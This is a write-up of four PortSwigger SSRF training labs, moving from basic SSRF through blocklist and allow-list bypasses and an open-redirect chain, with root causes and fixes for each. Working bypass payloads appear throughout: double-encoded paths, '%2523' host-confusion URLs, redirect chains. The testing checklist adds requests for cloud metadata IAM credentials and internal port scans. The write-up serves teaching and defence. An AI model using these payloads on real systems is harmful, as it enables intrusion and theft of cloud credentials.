# SSRF — Four Labs, Four Layers of Trust

Server-Side Request Forgery is one sentence long: **the application takes a URL from the user and fetches it from the server.** Everything else — the filters, the encodings, the redirects — is the story of how developers try to make that sentence safe and fail.

All four labs below were solved on PortSwigger Web Security Academy in a single session: one Apprentice, two Practitioner, and one Expert.

---

## 1. The one question

> **Where does the request actually come from — my browser, or their server?**

If the answer is "their server", then every address means something different than it does from my machine:

| Address | From my browser | From their server |
|---|---|---|
| `localhost` / `127.0.0.1` | my own machine | **the application itself** |
| `192.168.x.x`, `10.x.x.x` | nothing | **their internal network** |
| `169.254.169.254` | nothing | **cloud metadata endpoint** |
| `[::1]` | nothing | loopback again |

The bug is not the URL. The bug is that the server has reachability the user does not — and it lets the user choose the destination.

---

## 2. Lab — Basic SSRF against the local server

**Goal:** reach the admin interface, which is only available from `localhost`, and delete `carlos`.

### Observation

The "Check stock" button sends:

```http
POST /product/stock HTTP/2
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

Decoded:

```
stockApi = http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

A complete URL, supplied by the client, fetched by the server. No validation of the destination.

### Exploit

```http
stockApi=http://localhost/admin
```

### Proof

`200 OK`, and the body is the **internal admin panel**, not an error page:

```html
<span>wiener - </span>
<a href="/admin/delete?username=carlos">Delete</a>
```

The path was not guessed — it was read from that response.

Then:

```http
stockApi=http://localhost/admin/delete?username=carlos
```

→ `302 Found`, `Location: /admin`. Lab solved.

### Root cause

No destination validation at all. The server is a proxy for whoever sends the request.

### Fix

Allow-list destinations by scheme, host **and** port; resolve the hostname and reject private/loopback/link-local ranges **after** resolution; do not follow redirects; return only the data the feature needs — never the raw upstream response body.

---

## 3. Lab — SSRF with blacklist-based input filter

**Goal:** same objective, but the developer added a blocklist.

### Observation

```http
stockApi=http://localhost/admin
→ HTTP/2 400 Bad Request
"External stock check blocked for security reasons"
```

### Isolating the filter

One variable at a time:

| Request | Result | What it tells us |
|---|---|---|
| `http://127.0.0.1/admin` | blocked | blocklist covers more than the literal `localhost` |
| `http://127.1/admin` | blocked | shorthand forms of loopback are also covered |
| `http://127.1/` | **`200 OK`** | the **host** passes — the blocked word is `admin` |

Only the path was blocked. That single test changed the whole approach.

> **A blocklist can only match what it can see.** The filter compares strings; the HTTP client interprets meaning. Every bypass lives in the gap between the two.

### Bypass, attempt 1 — single encoding

```http
stockApi=http://127.1/%61dmin
→ 400 "External stock check blocked for security reasons"
```

Worse, not better. This proves something specific: **the filter URL-decodes before comparing**. It saw `admin`, because it decoded `%61` first.

### Bypass, attempt 2 — double encoding

```http
stockApi=http://127.1/%2561dmin
→ 200 OK, 3178 bytes of HTML
```

The layers:

```
I typed            %2561dmin
Server decodes     %61dmin      ← the filter inspects this. Not "admin". Passes.
HTTP client        %61dmin → decodes → admin
```

### Proof

The response was the internal admin panel; `/delete?username=carlos` was appended in the same form and the user was deleted.

### Root cause

The filter and the HTTP client decode a **different number of times**. One decode at validation, two in use — a gap of exactly one `%25`.

### Fix

Do not filter strings — **resolve and validate**. Parse the URL, resolve the hostname to an IP, and check the resolved IP against private ranges. Reject anything that fails; never rely on substring matching against a list of forbidden words.

---

## 4. Lab — SSRF with filter bypass via open redirection

**Goal:** same objective, with a filter that string matching cannot beat.

### Observation — and a correction

The `stockApi` in this lab is **not an absolute URL**:

```http
stockApi=%2Fproduct%2Fstock%2Fcheck%3FproductId%3D3%26storeId%3D1
        = /product/stock/check?productId=3&storeId=1
```

It is a **relative path**. The application prepends its own host.

Sending an absolute URL taken from the previous lab (`http://stock.weliketoshop.net:8080/...`) returned:

```json
HTTP/2 400 Bad Request
"Invalid external stock check url 'Invalid URL'"
```

Two lessons from that error, both worth more than the lab:

1. **A payload copied from one target can be wrong on the next.** Read the baseline request of *this* application before modifying anything.
2. **`blocked` and `Invalid URL` are different sentences.** The first means the filter saw you. The second means your request never parsed. Diagnosing the wrong one wastes an hour on the wrong layer.

### The second vulnerable endpoint

Browsing products revealed:

```http
GET /product/nextProduct?currentProductId=2&path=/product?productId=3
→ 302 Found
   Location: /product?productId=3
```

The `path` parameter is the redirect destination, taken from the client and never validated. Setting it to an absolute URL confirmed it:

```http
GET /product/nextProduct?currentProductId=2&path=http://127.0.0.1/
→ 302 Found
   Location: http://127.0.0.1/
```

**Open redirect.** The application will send anyone anywhere it is told.

### Exploit — chain the two

Now the `stockApi` stays a path on the application's own host — which the filter accepts, because nothing about it is forbidden:

```
stockApi = /product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin
```

Encoded into the body (every reserved character, including the `&` and `?` that belong *inside* the `path` value):

```
stockApi=%2Fproduct%2FnextProduct%3FcurrentProductId%3D1%26path%3Dhttp%3A%2F%2F192.168.0.12%3A8080%2Fadmin
```

### What happens inside the server

```
filter sees : /product/nextProduct?…        → a relative path, nothing forbidden → allow
server      : fetches its own /product/nextProduct?…
response    : 302 Location: http://192.168.0.12:8080/admin
server      : follows the redirect → internal admin panel
```

The filter validated **one request**. The application executed **two**.

### Proof

`200 OK` with the internal admin panel body, then the same trick against `/admin/delete?username=carlos` — user deleted, lab solved.

### Root cause

Two weaknesses, neither sufficient alone:

1. The stock check accepts a client-supplied path and follows redirects.
2. Another endpoint performs an unvalidated redirect.

The filter is not weak — it is **correctly implemented at the wrong layer**. It guards the first request and cannot see the second.

### Fix

Break either link and the chain fails:

- **Do not follow redirects** in server-side fetches. This alone breaks this lab.
- **Validate the `path` parameter** in `nextProduct` against an allow-list of internal destinations, or replace it with a product id.
- Validate the **final** destination, not the submitted one.

---

## 5. Lab — SSRF with whitelist-based input filter (Expert)

**Goal:** same objective, against an allow-list. Only one host is permitted.

### Observation

The baseline is an absolute URL again:

```
stockApi = http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

Three probes, one variable each, mapped the control:

| Payload | Response | Conclusion |
|---|---|---|
| `http://127.0.0.1/…` | `400 "External stock check host must be stock.weliketoshop.net"` | the check is on the **host** |
| `http://stock.weliketoshop.net:8080/admin` | `400 "Missing parameter"` | the host **passed** — the path is unconstrained |
| `http://stock.weliketoshop.net:8080@127.0.0.1/` | `400 "External stock check host must be …"` | the parser is **correct** — userinfo `@` does not fool it |

The third result is the important one. A naive *"does the string contain the allowed host"* check would have fallen to `@`, which is the first trick everyone tries. It did not. This validator genuinely parses the URL and extracts the hostname.

### The idea: three parsers, three opinions

```
http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
     └─ host I want ──┘  └?┘ └─────── host the filter sees ──────┘
```

| Component | What it sees |
|---|---|
| The whitelist validator | `stock.weliketoshop.net` → allowed |
| The decoder | `%2523` → `%23` → `#` → the authority **ends here** |
| The HTTP client | connects to `localhost:80` |

`#` marks a fragment: everything after it is not part of the address. The validator decoded once and saw a harmless string; the client decoded twice and saw a delimiter.

### Exploit — the stepping stones

Each step is evidence, not a guess:

| # | Payload | Response | What it proves |
|---|---|---|---|
| 3 | `http://username@stock.weliketoshop.net/` | `500` | the parser accepts userinfo |
| 4 | `http://username#@stock.weliketoshop.net/` | **`400`** | a **raw** `#` is decoded by the filter → rejected |
| 5 | `http://username%2523@stock.weliketoshop.net/` | **`500`** | the filter passed it! the crash is the seam |
| 6 | `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos` | **`302 Location: /admin`** | 🎯 executed |

Step 5 is the turning point. A `500` is not a failure — it is the server *attempting the connection the filter was supposed to prevent*. The validator approved a URL that the HTTP client could not resolve, because the two disagreed about where the host ended.

### Proof

The admin interface was reached and `carlos` deleted; `302 → /admin` is the confirmation redirect.

### Root cause

The URL is parsed **twice, by two different components, with different decoding rules**:

1. The validator decodes the value once (form decoding), then parses it and reads the hostname.
2. The HTTP client receives the once-decoded value and interprets `%23` as a fragment delimiter, which terminates the authority.

Validation happens at **parse time** on one representation; use happens at **request time** on another. Nothing guarantees the two are the same.

### Fix

- Validate on the **URL object the client will actually use** — build it once, validate it, then pass *that object* to the fetch call.
- Reject URLs containing `@`, `#`, `%23`, or percent-encoded delimiters in the authority.
- Resolve the hostname and check the resolved IP against private ranges.
- Disable redirect following and re-validate on every hop.
- Never return the raw upstream body.

---

## 6. The pattern

| Lab | What the server trusted | Where the bypass lived |
|---|---|---|
| Basic SSRF | the client's URL, completely | no filter at all |
| Blacklist | a substring check on the URL | the gap between one decode and two |
| Open redirect | a relative path, then followed a redirect | a second endpoint the filter cannot see |
| Whitelist (Expert) | a URL parsed by the validator | the gap between *parse time* and *request time* |

Every step up adds a control, and every control adds a seam. **The seam is the vulnerability.**

---

## 7. Findings table

| # | Lab | Class | Impact | Severity |
|---|---|---|---|---|
| 1 | Basic SSRF | SSRF — no validation | internal admin access, user deletion | Critical |
| 2 | Blacklist filter | SSRF — filter bypass by double encoding | same, against a "protected" endpoint | Critical |
| 3 | Open redirection | SSRF + open redirect (chained) | same, defeating a path-only control | Critical |
| 4 | Whitelist filter (Expert) | SSRF — authority termination via double-encoded `#` | internal admin access against a host allow-list | Critical |

In production, the impact of the same primitive grows: `169.254.169.254` yields cloud credentials, and internal-only APIs accept unauthenticated calls from `localhost`.

---

## 8. Remediation

1. **Do not let the client choose the destination.** Accept an identifier, map it server-side to a URL.
2. **Allow-list, do not blocklist.** Scheme + host + port, exact match.
3. **Resolve, then validate the IP.** Reject loopback, private, link-local and metadata ranges (`169.254.0.0/16`, `fd00::/8`) **after** DNS resolution — checking the hostname is not enough.
4. **Disable redirect following** in the HTTP client, or re-validate every hop.
5. **Validate once, in one place, at the point of use** — not at the point of input. Encoding-count mismatches disappear when there is only one decoder in the path.
6. **Return data, not pages.** The stock check needs a number. Returning the raw upstream body turns a minor SSRF into full read access.
7. **Segment the network.** A web server should not be able to reach the admin interface on `192.168.0.12:8080`.
8. **Fix open redirects separately.** They are low severity alone and become critical in a chain.

---

## 9. Testing checklist

- [ ] Does any parameter contain a full URL, hostname or path? Send it to `http://127.0.0.1/` and read the body.
- [ ] Does the app take a **relative path**? Try an absolute URL, then try the path form again — note which the server expects.
- [ ] Blocked? Isolate the blocked token: remove the path, then the host, one at a time.
- [ ] Blocked on a word? Try `127.1`, `2130706433`, `0x7f000001`, `%2561dmin`, `%2e%2e`, case variants.
- [ ] Filter passed? Look for a **second endpoint** on the app that redirects (`path=`, `url=`, `redirect=`, `next=`, `return=`).
- [ ] Chain them: put the open redirect **inside** the SSRF parameter.
- [ ] Allow-list? Probe it: change the host, then the path, then add `@user` before the allowed host, then `#`, then `%2523`.
- [ ] On cloud targets, request `http://169.254.169.254/latest/meta-data/iam/security-credentials/`.
- [ ] Port scanning through the SSRF: `:22`, `:3306`, `:6379`, `:9200` — response timing and error text reveal what is listening.

---

## 10. Lessons

1. **Read the baseline request of *this* application before writing a payload.** A URL copied from a previous lab cost three rounds of debugging: the target took a relative path, not an absolute URL.
2. **`Content-Length` is an instruction, not metadata.** A hand-edited body with a stale length makes the server read a truncated request. The symptom is not a length error — it is a misleading `Invalid URL`. Check it first, always.
3. **Distinguish the messages.** `blocked for security reasons` = the filter saw you. `Invalid URL` = it never parsed. Different layers, different fixes.
4. **Isolate one variable.** `127.1/admin` blocked, `127.1/` allowed — that one test named the blocked token, where guessing would have taken ten requests.
5. **Filter behaviour tells you its design.** `%61` blocked means it decodes before comparing; therefore `%2561` works. The failure was information, not a setback.
6. **A silent `302` can be success.** `Location: /admin` after a DELETE means the action ran and the app redirected. Read the `Location`, not the status alone.
7. **The best bypass does not touch the filter.** In lab 3 the filter was never wrong — it was simply guarding the wrong request. Chaining an open redirect made it irrelevant.
8. **A `500` can be the breakthrough.** In the Expert lab, the error appeared at exactly the step where the filter approved a URL the HTTP client could not resolve. The crash marked the seam between the two parsers. Do not dismiss server errors as "not working yet" — read which component produced them.
9. **Validation at parse time is not validation at request time.** The strongest filter in these four labs parsed correctly, and still lost, because the client parsed again with different rules.
10. **Read the response body, not the title.** The proof of SSRF is never `200 OK`; it is internal data you should not have — an admin panel, a user list, a metadata document.
11. **Impact grows with the network.** The same primitive is low severity against a public host and critical when the internal network holds admin panels or cloud credentials.
